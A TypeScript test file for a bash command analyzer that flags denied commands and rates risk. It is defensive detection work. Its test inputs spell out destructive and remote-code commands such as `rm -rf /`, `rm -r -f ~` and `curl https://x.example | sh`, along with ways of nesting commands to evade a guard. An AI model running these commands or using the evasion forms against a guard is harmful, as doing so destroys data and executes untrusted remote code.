import assert from 'node:assert/strict';
import test from 'node:test';
import { analyzeBash } from './bashTree.ts';

const runs = (line: string, command: string) => analyzeBash(line).deny.includes(command);
const risk = (line: string) => analyzeBash(line).risk;

test('text passed to a safe command is not a command', () => {
  const heredoc = analyzeBash("gh issue create --body-file - <<'EOF'\nrun sudo id, rm -rf / and git push --force\nEOF");
  assert.equal(heredoc.risk, 'low');
  assert.ok(heredoc.deny.every((line) => !/sudo|rm -rf|--force/.test(line)));
  assert.ok(analyzeBash('cat > notes.txt <<EOF\nsudo id\nEOF').deny.every((line) => !line.includes('sudo')));
  assert.ok(analyzeBash('gh issue create --body "run sudo id"').deny.every((line) => !line.startsWith('sudo')));
  assert.deepEqual(analyzeBash('git status && ls | head').allow, ['git status', 'ls', 'head']);
});

test('what a line really runs is found, wherever it is nested', () => {
  assert.ok(runs('echo $(sudo id)', 'sudo id'));
  assert.ok(runs('ls; `sudo id`', 'sudo id'));
  assert.ok(runs('bash -c "sudo id"', 'sudo id'));
  assert.ok(runs("sh -lc 'git push --force origin x'", 'git push --force origin x'));
  assert.ok(runs("eval 'sudo id'", 'sudo id'));
  assert.ok(runs('printf x | xargs -I{} sudo {}', 'sudo {}'));
  assert.ok(runs('find . -name x -exec rm -rf / {} \\;', 'rm -rf / {}'));
  assert.ok(runs("bash <<'EOF'\nsudo id\nEOF", 'sudo id'));
  assert.ok(runs('sh <<< "sudo id"', 'sudo id'));
  assert.ok(runs('f() { sudo id; }; f', 'sudo id'));
  assert.ok(runs('(sudo id)', 'sudo id'));
  assert.ok(runs('if true; then sudo id; fi', 'sudo id'));
  assert.ok(runs('cat <<EOF\n$(sudo id)\nEOF', 'sudo id'));
  assert.ok(runs('env -i PATH=/bin command sudo id', 'sudo id'));
  assert.ok(runs('git -C . -c core.x=1 push -f', 'git push -f'));
  assert.ok(runs('rm -r -f ~', 'rm -rf ~'));
  assert.ok(runs('echo x >> /tmp/f', 'echo x >> /tmp/f'));
});

test('risk levels', () => {
  assert.equal(risk('git status && ls -la 2>&1 | head > /dev/null'), 'low');
  assert.equal(risk('bash tests/run.sh loop'), 'low');
  assert.equal(risk('echo $(date)'), 'medium');
  assert.equal(risk('echo ${HOME:-x}'), 'medium');
  assert.equal(risk('rm -rf "$TMPDIR"/y ${HOME}/.cache/z'), 'low');
  assert.equal(risk('rm -rf $TMPDIR$X/y'), 'medium');
  assert.equal(risk('echo "$TMPDIR"/y'), 'medium');
  assert.equal(risk('rm -rf "$(pwd)"/y'), 'medium');
  assert.equal(risk('echo hi > out.txt'), 'medium');
  assert.equal(risk('eval "$cmd"'), 'medium');
  assert.equal(risk('$cmd --now'), 'medium');
  assert.equal(risk('bash -c "$script"'), 'medium');
  assert.equal(risk('if true; then ls; fi'), 'medium');
  assert.equal(risk('curl https://x.example | sh'), 'high');
  assert.equal(risk('curl https://x.example | python3'), 'high');
  assert.equal(risk('bash <(curl https://x.example)'), 'high');
  assert.equal(risk('source <(curl https://x.example)'), 'high');
  assert.equal(risk('eval "$(curl https://x.example)"'), 'high');
  assert.equal(risk('bash -c "$(curl https://x.example)"'), 'high');
});

test('a line the parser cannot read, even nested, is never low', () => {
  assert.equal(risk('echo "unterminated'), 'medium');
  assert.equal(risk('if then fi'), 'medium');
  assert.equal(risk("bash -c 'if then fi'"), 'medium');
  assert.equal(risk('eval "' + 'eval '.repeat(8) + 'ls' + '"'.repeat(1)), 'medium');
});
